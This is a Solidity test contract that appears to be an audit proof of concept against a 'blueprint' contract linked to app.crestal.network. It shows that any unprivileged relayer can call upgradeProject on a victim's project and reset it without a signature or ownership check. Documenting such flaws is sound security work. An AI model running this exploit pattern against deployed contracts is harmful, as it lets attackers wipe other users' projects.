// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_426_L07_r1 is ExhibitHarness {
    bytes32 constant PID = bytes32(uint256(0x1234));
    string constant REC = "base64RecParam";
    string constant URL = "app.crestal.network";

    function _victimSig() internal view returns (bytes memory sig, address victim) {
        uint256 pk = 0xA11CE;
        victim = vm.addr(pk);
        bytes32 digest = blueprint.getRequestProposalDigest(PID, REC, URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        sig = abi.encodePacked(r, s, v);
    }

    function _createViaSig() internal returns (address victim) {
        bytes memory sig;
        (sig, victim) = _victimSig();
        vm.prank(address(0xBEEF)); // relayer submits victim's signed request
        blueprint.createProjectIDAndProposalRequestWithSig(PID, REC, URL, sig);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        address relayer = address(0xCAFE);
        _attacker(relayer);

        address victim = _createViaSig();
        _victim(victim);

        // Unprivileged relayer resets the victim's project directly, no signature/role.
        bytes memory data = abi.encodeWithSelector(blueprint.upgradeProject.selector, PID);
        bool ok = _bypass("anyoneCanUpgradeProject", address(blueprint), data);
        assertTrue(ok, "upgradeProject bypass failed");

        // Confirm the reset took effect: a second unprivileged upgrade still succeeds
        // (state was zeroed and no ownership check exists).
        vm.prank(relayer);
        blueprint.upgradeProject(PID);
    }
}
